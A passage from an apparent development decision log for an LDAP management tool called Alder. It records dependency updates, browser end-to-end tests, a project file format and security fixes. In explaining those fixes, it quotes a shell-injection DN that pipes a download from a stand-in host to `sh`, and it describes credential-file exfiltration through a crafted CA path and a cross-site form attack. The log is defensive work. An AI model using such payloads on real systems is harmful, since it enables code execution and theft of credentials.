alerts were disabled and no job ran govulncheck.

**The floor is now `go 1.27.2`, and it is the only place the version is
written.** The workflows read it with `go-version-file`. Before, five jobs
each pinned `"1.25"`, three of them without `check-latest`, so each could
build on whichever patch the runner had cached -- and the release job was
one of those. A minimum in go.mod also means an older Go switches up to it
rather than compiling against an unpatched standard library; the Docker
build image sets `GOTOOLCHAIN=local`, so there an image older than the
floor fails outright, which is the right failure.

**Four modules moved to the minimum version that fixes them, not to
latest.** x/crypto 0.56.0, x/text 0.41.0, fasthttp 1.70.0, klauspost
compress 1.18.7. `@latest` was tried first and pulled in a new transitive
dependency (a Brotli library for newer fasthttp), which this repository does
not add without asking, and moved fasthttp twenty-four minor versions under
Fiber. The minimum fixes moved it nineteen, added nothing, and dropped one
module (`valyala/tcplisten`). `asn1-ber` and `pflag` changed from indirect
to direct because the code imports them directly; Go 1.27's tidy says so.

**govulncheck is a CI job now**, in source mode: it follows the call graph
and fails only on what the code reaches, so an advisory in a function we
never call does not block anything, and a new one in something we do call
fails the next pull request -- which is how anybody here learns it is time
to move the toolchain. One advisory remains and is not reached:
`x/crypto/openpgp` is unmaintained, has no fixed version, and is not
imported.

**The lint had been lying, and only the toolchain change revealed it.**
golangci-lint v2.13.2 could not decode Go 1.27.2's export data, failed to
type-check, and printed "0 issues" with exit 0. A version that lints
nothing and reports a clean run is worse than no linter. Bumped to v2.14.0,
and both CI and `task lint` now fail when the output contains a
type-checking error. Proved both ways: v2.14.0 passes, v2.13.2 fails with
exit 201 while still printing "0 issues".

CI builds the linter with `go install` now rather than downloading it
through the action, so it is the same binary a developer gets.

### 2026-10-10 — the frontend brought up to date, except TypeScript

Every frontend package moved to its latest version but one. Done a group
at a time, each verified and committed on its own, so a regression points
at its cause: the in-range updates; vitest 3 to 5, which cleared the last
two npm advisories; vite 6 to 8 with its React plugin; lucide-react 0.474
to 1.x; and openapi-fetch 0.13 to 0.17. `npm audit` now reports nothing,
development dependencies included.

**TypeScript stays on 5.9, deliberately.** TypeScript 7 is the native
rewrite, and its package's main entry now exports only a version string;
the compiler API moved under `unstable/`. Two tools here are built on that
API and neither supports 7 yet, both at their latest:

- typescript-eslint accepts `>=4.8.4 <6.1.0`;
- openapi-typescript accepts `^5.x`, and prints the generated client
  through the compiler API -- so moving would break `task generate`, and
  with it the spec-first rule in section 4 of the charter.

Revisit when both publish support. Until then 5.9.3 is the newest 5.x and
is what is installed.

**What the type checker could not prove was checked against the real
server.** openapi-fetch is pre-1.0, so a minor can break, and it carries
every API call; types cover the call sites, not how a DN is encoded in a
query string or how an error body reaches `unwrap()`. Both went through
the browser: an escaped comma (`cn=Liddell\, Alice`) and a non-ASCII DN
round-trip, a missing entry comes back as the server's own "No such entry"
with its result code, and a delete was planned, reviewed as LDIF, applied,
and confirmed gone in 389 DS. lucide 1.0 renamed icons; every import
still resolves and the tree draws the same glyphs. No console errors on a
clean load.

Vite 8 bundles with Rolldown. The output is the same size to a kilobyte
(855 kB raw, 244 kB gzip, under the 1000 kB ceiling) and the build takes
about 2.4 seconds instead of 16 to 80.

### 2026-10-10 — end-to-end journeys, in a real browser

Everything below the UI was proved against both servers; the UI itself was
proved by hand, in a browser, one release at a time. `test/e2e` is a
Playwright harness that drives the real SPA, served by the real binary,
against the same OpenLDAP and 389 DS the conformance suite uses. It starts
with one journey -- edit an attribute: plan, review the LDIF, apply, verify
-- and is built so the interrupted-write journey can be added next without
new machinery. Playwright was approved as a dependency for this; it lives
in its own `package.json` under `test/e2e`, not in `web/`, so the SPA's
dependency tree and its audit are unchanged.

**One project per directory server.** Every journey runs against both, as
the conformance suite does, because a journey that only tried one server
would quietly lower the bar section 3 of the charter sets.

**The last step asks the directory, not Alder.** Ground truth is read with
the server's own `ldapsearch`, inside its container, on the loopback -- a
different client and a different code path. A UI that shows its own write
back proves only that it agrees with itself. The same journey also checks
that nothing reached the directory while the review dialog was open: the
confirm click is the write, not the dialog.

**The review step asserts the record, not that a dialog opened.** The
change type, the `replace:` line and the new value, as the server rendered
them. That is the "exact LDIF first" rule from the charter, tested where a
person meets it.

**Every journey connects through a TCP proxy a test can sever.** It passes
bytes straight through -- TLS still terminates in Alder, verified against
the harness CA, with "Certificate name override" set to `localhost` as an
operator connecting by address would set it. Routing every journey through
it means the seam the interrupted-write journey needs is exercised by every
other journey, rather than being switched on only for the one test that
depends on it. `cut()` can be called repeatedly and `opened()` counts
dials, because the browser work behind 1.36 showed a single cut is usually
absorbed by the baseline re-read before the write.

**The journey drives the page by label and role, and that found a gap.**
The value inputs in the attribute editor had no accessible name -- the
attribute's name was beside them, not attached to them -- so neither a
screen reader nor a test could tell `description` from `mail`. They are
named now: the attribute name, or "mail, value 2 of 3" when there are
several. No test IDs were added; a test that needs one is reporting
something a person using assistive technology would also miss.

**Disposable entries, removed whatever happens.** Each journey creates its
own entry out of band with a token unique to the run, and removes it in a
`finally`. An entry left behind breaks the conformance inventory checks on
the next run. The token is short on purpose: LDIF folds lines at 76
characters, and a check against a folded line would fail for a reason that
has nothing to do with Alder.

**In CI the journeys run in the conformance job,** on the harness that job
has already brought up, rather than in a job of their own that would start
all four servers a second time. They run whether or not the suite passed,
and the report and traces are kept on failure. Locally, `task test:e2e`
expects the harness up; `task test:e2e:up` brings it up, runs, and tears it
down.

### 2026-10-10 — the interrupted write, driven on purpose

The second journey. The connection dies while a change is going out, and
the journey checks the four things 1.36 promised: the answer is 409
`write_outcome_unknown`, the change is not sent again, the panel says the
change *may* have been applied rather than that it was refused, and
"Check the directory" reads the verdict.

**Deterministic, not a race.** The browser work behind 1.36 reached this
state by cutting repeatedly until a cut fell between the baseline re-read
and the write, which is fine for a person and useless for CI. The proxy
cannot read TLS, but it can see sizes. The journey types a 1000-character
value, making the modify request the one large thing the client sends
(over 1100 bytes; measured, every other request during an apply is under
150), and the proxy acts on the first request over 800 bytes. Two modes
give both sides of the ambiguity on demand, on both servers:

- *lose the reply*: the write is forwarded and applied, the server's
  answer is swallowed, the connection severed. Verdict: applied.
- *lose the write*: the connection is severed before the write is
  forwarded. Verdict: not applied -- and the journey then makes the change
  again the ordinary way, with a fresh plan, and sees it land.

Twelve consecutive runs, twelve passes. The value is 1000 characters, not
4000, because the editor holds a value to the `{1024}` bound in
`description`'s syntax -- which is how the first attempt found out.

**"Not resent" is measured, and the first measurement was wrong.** A resend
has to dial, so the proxy counts dials. The first version counted until the
panel rendered and saw a second dial every time. The timeline showed it
arriving a millisecond after the 409 was sent, from a `/tree` request that
had been running before the cut. So the journey waits for the page's
network to go quiet before arming, and counts at the moment the apply's
answer arrives. In the lose-write case the directory itself is the second
witness: a resend would have landed.

**What it found: the dialog still offered to resend.** The panel says Alder
will not send the change again by itself, and two buttons below it --
"Apply to the directory" and "Add to changeset" -- stayed enabled, each of
which sends the change again against a review of a directory that may
have moved. Both are disabled now while the outcome is unknown; the way
back is the one the panel names, a fresh plan from the entry. The
journey's assertion failed on both servers before the fix and passes
after.

**The same hole in the changeset is open, and is a decision.** After a run
stops at a change whose outcome is unknown, that change stays staged
(only applied ones are removed) and "Apply N changes in order" is enabled
again, under a note saying applying again "resumes rather than repeats" --
untrue for that one change. What should happen to it depends on the
verdict, so it is not fixed in passing.

**Also seen, not fixed here.** The tree handler asks `HasChildren` once per
child, so a page of 100 children is 101 searches. It showed up as a few
hundred requests in a twenty-second journey.

### 2026-10-10 — the changeset no longer offers to resend an unknown change

The hole the interrupted-write journey left open, closed as recommended
and confirmed. After a run stops at a change whose outcome is unknown,
applying is **held** until the directory has been checked, and the verdict
decides what happens to the change:

- **applied** -- it leaves the changeset. Leaving it staged invited a
  second, separate change.
- **not applied** -- it stays, and the run may go again only from a fresh
  "Check against the directory", so it is planned against the directory as
  it is now rather than as it was reviewed before the interruption.
- **conflicted** or **undeterminable** -- applying stays held, with a line
  saying to look at the entry; it is released when the operator removes
  the change.

The reason is shown beside the disabled button rather than leaving a grey
button to be puzzled over, and the result panel cannot be dismissed while
it holds the only "Check the directory". Its closing note no longer says
re-applying "resumes rather than repeats" when the run stopped on an
unknown change, because for that change it would have repeated it.

**A second bug, under the first.** A run's outcomes are numbered by what
was *sent*. With a checked plan that dropped a change that would do
nothing, that is not the staged list -- and the screen read
`staged[o.index]` anyway. After a partial run it could remove the wrong
change and leave an applied one staged; after an interrupted run, "Check
the directory" asked about the wrong change, and would have answered
confidently. A run now carries the staged id of each change it sent, and
which staged changes a plan sends is decided in one place
(`sentStagedIndices`) that `changesFromPlan` itself uses, so the two cannot
drift.

**Found by writing the journey, too:** when the verdict emptied the
basket, the screen redrew the result panel in its empty layout and the
answer was lost -- it offered "Check the directory" again as if nothing
were known. The verdict is held by the screen now, not only the panel.

Proved with two changeset journeys on both servers, interrupted
deterministically like the single-change ones. Against the SPA before this
change both fail where expected -- "Apply in order" enabled after an
interrupted run -- and with it all ten journeys pass, the interrupted ones
twenty-four times out of twenty-four.

### 2026-10-10 — the tree stops probing leaves

A tree listing asked every child, one search each, whether it had children
of its own: a page of a hundred entries was a hundred and one searches.
The E2E journeys showed it as several hundred requests in a twenty-second
run, almost all of them asking a user entry whether it had children.

**The listing now asks for `hasSubordinates` and `numSubordinates`, and an
entry the server already calls childless is not probed.** Everything else
still is, with the bind's own access, exactly as before.

Why not trust the counts outright: they are computed by the server without
regard to what this bind may see. "TRUE" or "3" can name children the
access rules hide, and the node would draw an expander that opens onto
nothing -- the opposite of the existing rule that a node is drawn as what
the user's access actually permits. "FALSE" and "0" carry no such doubt:
no children means no visible children. So the counts only ever *save* a
probe; they never decide that a node has children. An entry where neither
is published, or this bind cannot read them, is probed as before. Both
target servers publish `hasSubordinates`; that is read from each entry,
not assumed from which server is answering.

Proved, not argued: a conformance test lists the suffix, `ou=people` and
`ou=groups` through the real `/tree` endpoint and checks every node
against the old probe asked with the same identity -- as the administrator
and as the delegated account the access rules restrict, on both servers.
Measured on the harness, listing `ou=people` (305 leaves) went from 219 ms
to 14 ms on OpenLDAP and from 834 ms to 134 ms on 389 DS, over loopback.
Over a real network each probe skipped is a round trip saved, so the
difference grows with distance.

### 2026-10-10 — the charter, committed

Code comments and this log cite "section 3 of the charter" and "section 4"
throughout, and the charter was a file kept out of git. A reader could
not follow a single one of those references. `CHARTER.md` is now in the
repository, with the same section numbers, so every existing citation --
including the four older entries here that name `CLAUDE.md` -- points at
the right section of it.

**It is the public part, not the whole working document.** Product, scope,
target servers, stack, layout, the core abstraction, the hard rules and
the harness. Left out: the notes on how the maintainer works with
contributors and tools, the milestone plan that has been delivered, and
the reasoning behind keeping dual-licensing open, which lives with the
licence decision above.

**It describes what is true now, not what was planned.** The Go floor is
the one in `go.mod`, the in-scope list includes what was added on the
record since, and the scope section names the project format confirmed
today as a specification only.

**Writing it found a contradiction.** CONTRIBUTING said editing the
configuration tree "including access rules" was in scope, a line from
2026-09-04. The 1.19 decision three weeks later says access rules are read
and never written, and the code agrees: the editor treats `aci` and
`olcAccess` as edited elsewhere. CONTRIBUTING now says what the code does
and points at the charter for scope.

### 2026-10-10 — the project format, confirmed as a specification

A scope change, confirmed before anything was written for it: the Alder
project format -- an `alder.yaml` declaring the subtrees a repository is
responsible for and the environments it plans against. What is confirmed
is the specification, `docs/PROJECT.md`, and only that. No code until it
has been reviewed and its open questions answered.

It is shaped by four commitments already on the record, each of which it
keeps rather than bends: absence from a document never means deletion, so
a managed subtree reports entries it does not mention and never removes
them; Alder keeps no state, so there is no state file and every plan is
made against the live directory; secrets never sit in files and nothing
that widens a write comes from configuration, so a password is named by
environment variable or file and `--env` is command-line only; and the
plan engine is the existing desired-state plan, so the first slice --
`alder project validate` and `alder project plan --env` -- adds a file
format and almost no engine code.

One of those commitments collides with an offline `validate`: the client
commands have no LDIF parser by design. The specification recommends
reusing the server's own `internal/ldif` rather than requiring a server to
validate a file, and leaves that, with four smaller questions, for review.

### 2026-10-10 — the end-to-end journeys are complete, and stop here

Two more journeys finish the set: **drift** (snapshot an entry, change it
out of band, compare, apply the change the comparison proposes, confirm
with the directory) and **recovery** (apply with a recovery bundle,
download it, load it, review the compensation's plan, apply, confirm the
entry is back). With edit, the interrupted write and the interrupted
changeset, that is every path where Alder writes on a person's behalf
from a different starting point, on both servers.

**From here a journey is added when a bug escapes, not to cover more
screens.** Full UI coverage is not the goal. The conformance suite is
where behaviour against the two servers is pinned, and it is cheaper,
faster and more exact than a browser. A journey earns its place by
covering a path where the UI and the server have to agree and have been
seen not to -- each of the five found or guarded something real.

### 2026-10-10 — the project format, reviewed

All five open questions in `docs/PROJECT.md` were answered as recommended,
and the review added two things that matter more than any of them:

- **Project files hold no secrets.** The specification kept passwords out
  of `alder.yaml` and said nothing about the LDIF beside it, where a
  `userPassword` line would put a secret in Git -- the thing the export
  already refuses to do. `validate` refuses every attribute
  `schema.IsSensitive` names, with no option to include them.
- **Every plan names its environment and host.** Same DNs in every
  environment means a production plan reads exactly like a development
  one. The environment and host go above the plan, and the later `apply`
  refuses a plan made for another `--env`.

Two amendments make the client's rule enforceable rather than stated. The
rule becomes "no LDAP code; LDIF, DNs and the sensitive-attribute list only
through the server's own packages", and a `go list -deps` test will check
that `internal/cli` reaches neither the driver nor go-ldap. It would fail
today -- the client imports `internal/api` for its generated types, and
that package carries the server and the driver -- so the first slice
starts by generating the wire types into their own package. And `--env` is
excluded from `ALDER_*` with `envflags.Exclude`, the mechanism `--yes`
uses, so an inherited environment variable cannot choose production.

### 2026-10-11 — the project format's first slice

`alder project validate` and `alder project plan --env`, built as
`docs/PROJECT.md` specifies, with `go.yaml.in/yaml/v3` as the one new
dependency (approved; the maintained successor to go-yaml, with no
dependencies of its own). Strict decoding is what refuses unknown keys.

**The client's rule is a test now.** It imported `internal/api` for its
generated types, and that package carries the server and the LDAP driver,
so the client linked go-ldap while the docs said it had no LDAP code. The
types are generated a second time, from the same spec, into
`internal/apiclient`; CI checks that file against the spec like the
others; and a test fails if `internal/cli` reaches go-ldap, the driver or
the server. The review had worded the ban to include `internal/directory`
as well. That package holds no protocol code -- it is the
driver-independent model -- and the client already uses it through
recovery bundles, so the test forbids what "no LDAP code" means and no
more. The specification says so where the rule is stated.

**Planning against the real servers found a rule the stub could not.**
The server reads every desired-state record as a possible add, so a record
without `objectClass` is refused even for an entry that exists. A project
therefore describes whole entries, and `validate` says so, offline, so a
project that validates also plans. The conformance test that found it
plans a project against both servers -- one entry to modify, one to add,
nothing written -- and stays as the guard.

Each environment names its own password variable, so a shell holding the
development password cannot hand it to production; `connection` grew two
optional fields for the variable names, and every other command reads
`ALDER_BIND_PASSWORD` exactly as before.

### 2026-10-11 — the project format, hardened before 1.37.0

Five things the first slice let through, each found by asking what a CI
job or a careless commit would do with it, each fixed in its own commit.

**A plan can say whether there is anything to do.** `alder project plan`
exited 0 whether or not the plan had changes, so "does this environment
match the repository?" needed a JSON parser. `--detailed-exitcode`, on
`alder project plan` and on `alder plan`, makes it the exit status: 0
nothing to change, 1 changes pending -- the meaning `diff` already gives 1
-- and 3 a change cannot be applied, which wins. **It is a flag, not a new
default, on purpose.** Exit codes are part of the 1.x promise, and 0 today
means "planned": a script that reads it that way would start failing on
every pending change, which is exactly the break the promise exists to
prevent. Asking for the stricter meaning costs one flag; assuming it would
cost every existing pipeline. Like `--json`, it is never read from the
environment. `apply` does not take it: its 0 already means "applied, or
nothing to do".

**A secret written by its OID is a secret.** `schema.IsSensitive` matched
names, so `2.5.4.35: {SSHA}...` -- userPassword -- passed `validate` and
could reach Git, and an export or the entry view would have treated it as
ordinary. A static table now maps every sensitive attribute with a
published OID to its name, options included, and both `IsSensitive` and
`Releasable` read through it, so validate, the export and the browser all
gain it at once. Static, because validate runs with no server to ask.
Every OID was checked against an RFC, a vendor's schema or the harness
servers' own published schemas, and the table says which. Five attributes
have no published OID that could be found -- `nsslapd-rootpw`,
`nsslapd-keypassword`, `nsds5ReplicaBindCredentials`,
`nsMultiplexorCredentials`, which 389 DS's schema does not define, and
`olcDbCryptKey`, which current OpenLDAP does not -- and stay matched by
name. A guessed OID would claim coverage nobody verified.

**A symlink cannot lead a project out of its directory.** Patterns with
`..` were refused, but a symlink inside the project could point anywhere on
the runner and was read. Matches and the project directory are now
resolved, and a file whose real path is outside is refused by name, never
read. The test that proves it showed the stakes when the check was
removed: the escaped file's DN surfaced in a problem message.

**alder.yaml is one document.** Only the first YAML document was decoded;
anything after a `---` was silently ignored. A second decode must now reach
the end.

**`**` is refused, not misread.** `filepath.Glob` has no `**`, so
`people/**/*.ldif` matched one level and quietly dropped the rest. A
pattern containing it is refused with a suggestion to list one pattern per
directory. No glob library was added to support it.

Running the whole E2E suite for this also found a race in the drift
journey, failing two runs in six: it waited for text that is on the page
before the snapshot is taken. It now waits for the capture itself.

### 2026-10-11 — the exit-code promise, broken once, on purpose

Hours after 1.37.0, before anyone outside the project had run it, three
exit codes changed. The 1.x promise covers exit codes, and this is the one
time it bends -- recorded here and in COMPATIBILITY.md so it stays the only
time.

**`--detailed-exitcode` says "changes pending" with 2, not 1.** 1.37.0
chose 1 because `diff` already used it for "differences found". That was
the wrong precedent. `diff` follows diff(1), where 1 means "they differ";
a plan answers a different question, and the tool people already wire into
CI for that question, `terraform plan -detailed-exitcode`, answers it with
2. A pipeline written against Terraform's convention should work against
Alder's without a lookup table. 0 stays "nothing to change", and 3 -- a
change that cannot be applied as written -- still wins. `ExitPending` is
its own constant with the same value as `ExitIncomplete`, because the two
mean different things and a reader of the code should not have to know
which command it is in to tell which.

**A command line Alder cannot parse exits 7, not 1.** An unknown command or
root flag exited 1 "as it always has" -- the same number as `diff`'s
"differences found", so a typo in a script read as a result. 7 is what every
other wrong command line already exits. Making every non-exit error 7 would
have labelled `alder serve` failing to listen as a usage error, which it is
not; serve now returns exit 8 for that, an unreadable key file and a failed
shutdown, and keeps 7 for being started wrongly.

**A panic exits 8.** The Go runtime exits 2 on a panic, which is now
"changes pending". `Execute` recovers, prints "alder: internal error" with
the stack, and exits 8, so a crash can never be read as an answer.

Why now and not never: the alternative was to keep 1 for pending changes
for the rest of 1.x, permanently out of step with the convention it was
meant to match, to spare users that did not yet exist. Shipped as a patch
with a plain `fix:` commit, because a breaking-change marker would make it
2.0.0, which would announce a break to everybody for a change that, in
practice, reaches nobody.

### 2026-10-11 — alder project apply, in one run

The second slice of the project format: `alder project apply --env NAME`
validates, connects, plans the project as desired state, shows the plan
under the environment and the directory, asks -- naming both -- and applies
exactly that plan with its baselines.

**One run, not a saved plan, decided before any code.** The specification
said a plan "carries the environment it was made for, and apply refuses one
made for a different --env", which assumed the Terraform workflow: plan in a
pull request, save it, apply the saved plan after merge. Alder's baselines
cannot carry that. Each is a MAC under a key that exists only in the server
process that issued it, so a saved plan would stop applying at the first
restart of the Alder server between review and merge -- and the failure
would arrive at the worst moment, after the change was approved. Planning
and applying in one run against one environment makes "a plan for another
environment" impossible rather than checked, and the question names the
environment and host before anything is written. Review still happens in
the pull request, with `project plan`; apply plans again against the
directory as it is at merge and shows that plan before applying it. A
saved-plan workflow waits for baselines that can outlive a process.

**One apply path.** Everything `alder apply` did after receiving a plan --
render it, refuse conflicts, ask or take `--yes`, refuse deletions without
`--allow-deletes`, apply with baselines, write the recovery bundle, account
for a run that stopped partway -- moved into one function both commands
call, in a refactor that changed no behaviour and kept every apply test
passing. The two commands cannot drift apart, because there is nothing to
drift.

**Nothing is sent unconfirmable.** Without a terminal and without `--yes`,
`project apply` refuses before connecting, so a CI job that forgot `--yes`
never opens a session on production to find out. `--yes`, `--env` and
`--project` are never read from `ALDER_*`: with the exclusion removed, the
test that guards it watched an inherited `ALDER_YES=true` apply to the
environment with no one asked.

Proved against both servers: the project applies, the directory holds what
it describes, `project plan --detailed-exitcode` then exits 0, and a second
apply has nothing to do.

### 2026-10-12 — alder project fmt, and the comments it keeps

The third slice of the project format, named in the specification as "a
tidier file, not a second format".

**The canonical form is the writer's.** A form defined by its own rules
would be a second LDIF dialect to keep stable. Defined as what
`ldif.Writer` produces, an export is already formatted, formatting one is a
no-op (a test says so), and the form is held still by the golden files that
already pin every byte Alder writes.

**Not built on parse and write.** The reader drops comments, so `Unmarshal`
then `Marshal` would have deleted every comment in a repository on the
first run -- the one thing a formatter must never do to a person's file.
`ldif.Format` works line by line instead: it unfolds exactly as the reader
does, rewrites each record line through the writer's own line renderer, and
leaves each comment where it was, verbatim. Comments are not refolded: they
are prose, and column 76 would break them mid-word.

**It proves itself before it writes.** Every call reads its own output back
and requires the same records, the same DNs and the same values in the same
order as the input; a mismatch refuses the file and writes nothing. A fuzz
test looks for the inputs where that check would fire, and for output that
does not format to itself. It found three on its first run -- two carriage
returns at the end of a line (the scanner drops one and the reader another),
a stray carriage return after a comment, and an attribute literally named
`dn` inside a record -- each fixed before this was committed.

**Validate first, all files before any.** A project that does not validate
is not touched, and every file is formatted in memory before the first is
replaced, so a file that cannot be formatted leaves the whole project as it
was. A file is replaced through a temporary beside it, keeping its
permissions, and a symlink inside the project is written through to its
target so it stays a symlink.

**`--check` exits 1.** It is the number `diff` gives "they differ", which is
the question `--check` asks. `terraform fmt -check` exits 3, but 3 already
means "cannot be applied as written" here.

### 2026-10-12 — unmanaged entries, reported beside the plan

The last slice the project specification named: for each managed subtree,
what the directory holds that no project file describes.

**Read with the snapshot capture, as the specification said, and for its
all-or-nothing.** A paged search for names alone would be cheaper, but a
capture is refused whole when it cannot read a subtree whole -- too many
entries, a server size limit, referrals -- so the report is never a list
that silently stops short. Only the names are kept from the document; the
values are read past.

**A report, not a result.** Unmanaged entries do not change the exit
status. `--detailed-exitcode` answers "does the directory match the
project?", and an entry the project does not mention is not part of that
question; making it one would turn every pre-existing entry into a
permanent "changes pending" with no change that could clear it. For the
same reason a subtree that cannot be read is said on standard error and
the plan stands.

**On `project plan`, not on `project apply`.** Apply's job is to write what
the project describes; the report is about what it does not, and is read
when reviewing, which is what `plan` is for.

**Names compared as the directory compares them**, with `dn.Equal`, so an
entry the server spells `UID=Alice` is the project's `uid=alice` and is not
reported.

### 2026-10-12 — a ca-file is certificates, and only certificates leave

`--ca-file` was read and sent to Alder as it stood, up to a megabyte,
because the server is what verifies the directory's certificate. For a
person typing the flag that was harmless. For a project it was not: an
environment in `alder.yaml` names both the Alder server (`api-url`) and the
CA file, and a pull request can change both. `ca-file:
/home/runner/.docker/config.json` beside an `api-url` of the author's
choosing made `project plan` post that file to them. The LDIF patterns were
already held inside the project, by real path; the environment's files were
not, and could not simply be, because an absolute path is how a password
file at `/run/secrets/...` is named.

**The guard is on what leaves, not on where the file is.** The client
parses the file as PEM, refuses it if it holds any block but `CERTIFICATE`,
a certificate that does not parse, or text outside the blocks other than
`#` comment lines (which distribution CA bundles carry), and sends only the
certificates, re-encoded. A refusal is before the session request, so
nothing at all is sent. The same rule applies to the flag on every client
command, since a file that is not certificates was never a working CA file.

**The rest is inherent, and is now said rather than implied.** The password
an environment names goes to the `api-url` the same environment names, so
whoever can change `alder.yaml` can redirect it -- as with any tool whose
configuration names a server and its credentials. `docs/PROJECT.md` now says
so plainly: `validate` connects to nothing and is safe on any pull request;
`plan` and `apply` with credentials belong to changes you trust.

### 2026-10-12 — SameSite is not the whole defence, and now does not have to be

The session cookie's comment said that with no CSRF token, SameSite=Strict
"is the whole defence". It is a defence against other *sites*. A sibling
subdomain -- `wiki.example.com` beside `alder.example.com` -- is the same
site, and so is every `http://localhost:<port>` beside an Alder on another
port, so a page there gets the cookie attached. It cannot send JSON across
origins without a preflight Alder never answers, but it can submit a form,
and Fiber's `BodyParser` decoded a form body into a `ChangeRequest` as
readily as JSON. A baseline is optional on `/changes/apply`, so an
auto-submitting form deleted an entry, or set a password, as whoever was
signed in. Shown with a test before the fix: the form's delete was applied.

**Two checks in front of every handler, neither of which a client Alder has
ever had trips over:**

- A body that is not `application/json` is refused with 415. The contract
  never offered anything else; both of Alder's clients send JSON; and the
  only types a cross-origin page can send without a preflight are form
  encoding, multipart and `text/plain`.
- A write a browser labels `Sec-Fetch-Site: same-site` or `cross-site` is
  refused with 403, whatever its body. Every current browser sends the
  header. The command line sends none, and "none" (a request the user made
  directly) is allowed.

**Not an Origin-against-Host comparison.** Behind a reverse proxy the Host
Alder sees is often not the one the browser used, so that check would
refuse the proxy's own users. Sec-Fetch-Site is computed by the browser and
survives any proxy. **Not a CSRF token** either: it would need a change to
both clients and the contract for a hole these two checks close.

### 2026-10-12 — the ldappasswd line is quoted for a shell

A password change has no LDIF, so its preview shows the equivalent
`ldappasswd ... -S <dn>` to copy. The DN went in bare. RFC 4514 escaping
is about DNs, not shells: it leaves `$`, backticks, parentheses, `|` and
`&` alone, so an entry named `cn=$(curl evil.example|sh)` produced a line
that ran a command on the machine of whoever pasted it -- and the person
resetting a password is rarely the one who named the entry. A test that
feeds the rendered line to `sh` created a file on disk before the fix.

The DN is now single-quoted with the same function the ldapsearch line has
always used, moved to `directory.ShellQuote` so there is one, and
`$LDAP_URI` is double-quoted beside `$BIND_DN` for the same reason. The
Ansible export was checked and is not affected: its one shell task takes
the LDIF on standard input.

### 2026-10-12 — the signing commands keep the client's rules, and a test keeps every command to them

CLI.md says only the connection flags read `ALDER_*`, and that `--force`
and `--output` never do. `alder key generate`, `alder sign` and `alder
verify` (1.15) never called `envflags.Exclude`, so every one of their flags
read the environment: an inherited `ALDER_FORCE=true` made `key generate`
silently replace an existing private key. They are excluded now, and
**a test walks every client command and fails on any flag outside the
Connecting table that reads the environment**, so the next command added
cannot forget the way these did. The exclusion was opt-out per command;
the test makes forgetting a red build.

Three smaller things in the same commands, fixed together:

- `verify --json` wrote its result and then, for an untrusted or invalid
  signature, an error document after it: two JSON documents where CLI.md
  promises one. The result is the answer; the exit status carries the rest,
  as `plan` already does.
- `sign --json --output -` sent the signed document and the report to the
  same stream. Refused as a usage error.
- `key generate` wrote the private key, then refused because the public
  key's path existed, leaving half a pair; and `--public-output` equal to
  `--output` with `--force` replaced the private key with the public one.
  Both paths are checked first, and one path for both is refused.

Reading these flags from the environment was never documented, so nothing
that followed the documentation changes.

### 2026-10-12 — a ceiling on sessions, and a reconnect lets go of the old one

Every session is a directory connection, held until it is closed or times
out, and opening one needs nothing beforehand: `POST /session` is how a
person authenticates, and an anonymous bind is a bind. A loop of requests
against any reachable directory therefore held one connection each for the
idle timeout -- file descriptors on Alder, connection slots on the
directory -- and `--max-in-flight` did not help, because each request
finishes quickly.

**`--max-sessions`, 256 by default, negative for none.** A connection
beyond it is refused with 503 before anything is dialled, so a full server
opens no directory connection only to close it. Sessions past their timeout
are reaped before a refusal, so nobody is turned away for a session nobody
holds. 256 is far above a team's use -- a session per browser tab or per
command-line run -- and is a ceiling on abuse, not a throttle, in the same
spirit as `--max-in-flight`. A per-address limit was considered and not
built: behind a proxy every request has the proxy's address.

**Reconnecting closes the session it replaces.** Connecting again from a
browser that already had a session overwrote the cookie and left the old
session open, unreachable, holding its connection and its bind password
until it timed out. It is closed at once now. Nothing is lost by it: the
cookie is per browser, not per tab, so every tab had already moved to the
new session.

### 2026-10-12 — which identity an operation runs as is decided on parsed DNs

A session with a configuration identity routes each operation by DN: below
the configuration root it goes over the configuration bind, elsewhere over
the data bind. The test was a lower-cased string ending in `,cn=config`,
which read `cn=a\,cn=config` -- one RDN at the root whose value holds a
comma -- as an entry below `cn=config`, and sent it over the configuration
identity. Such an entry is unlikely to exist, so the practical risk was
small; the rule it broke is not small, and the fix is the `dn` package's
own `HasSuffix`. The same comparison in the configuration warnings, and
the one DN the driver built by concatenation (`"cn=schema," +
ConfigContext`), go through the `dn` package too, per section 7 rule 2 of
the charter.

### 2026-10-13 — a failed connection does not describe the network to whoever asked

`POST /session` needs nothing beforehand, and a connection that failed
returned the driver's error as it was: `dial tcp 10.1.2.3:22: connection
refused`, an `i/o timeout`, a DNS failure, `x509: certificate is valid for
payroll.internal, not intranet`. With no `--allowed-targets` that made Alder a
probe of whatever network it sits on, for anyone who could reach it, with the
answers spelled out.

**Without a list, three fixed sentences; with one, the error as it was.**
Nothing at that address answered as a directory; a certificate Alder does not
trust; or the directory's own refusal of the bind, which was already cleaned
of its diagnostic text and reveals nothing a correct password would not. A
certificate is named rather than folded into "unreachable" because it is the
failure a person connecting to their own directory most needs told, and the
fix -- a CA, or a server name -- is in the same form. The reason itself goes to
the log, which is where the operator of a laptop instance reads it anyway.
With a list, every target is one the operator put there, there is nothing to
probe, and hiding the reason would only cost the person debugging it. "Capture
from another server" dials outward the same way and answers the same way.

**This narrows the oracle and does not close it.** Which sentence comes back,
and how long it took, still say whether something answered; a connection that
succeeds says it most plainly of all. Closing it means refusing to dial
addresses nobody approved, which is `--allowed-targets`, and making that the
default was considered and not done for the reason it is off by default
(2026-09-12). `SECURITY.md` says what is and is not hidden.

Validation errors and the refusal of plaintext LDAP are about the request, not
the network, and are repeated as before; the latter is now a named error
(`ldapdriver.ErrPlaintextRefused`) so it can be told apart without matching
its text.

### 2026-10-13 — a subtype of a secret is a secret, and authPassword is one

Whether a value is withheld was decided by the attribute's name or OID
against one table. `( 1.3.6.1.4.1.99999.1 NAME 'appPassword' SUP userPassword
)` has a name of its own, so its values -- the same hash `userPassword` would
have withheld, one `SUP` away -- reached the entry view, search results, LDIF
exports and plans. RFC 3112 `authPassword` was missing from the table
altogether.

**`authPassword` is listed, by name and by OID.** Its values are written
`scheme$salt$value`, with no `{scheme}` prefix, so `Releasable` reads one as a
credential and no export writes it even when asked for secrets. That is the
cautious mistake, and the viewer does not offer a scheme for it.

**Subtypes are learnt from every schema the process loads, and the set only
grows.** Per schema would be the more precise model, but the question "is this
sensitive" is asked in about thirty places, most of which hold an attribute
name and nothing else -- a plan, an export, a recovery bundle. Threading a
schema to all of them is a large change for no gain in safety, and the history
of this table (2026-09, `olcSyncrepl`) is of one path knowing a fact the
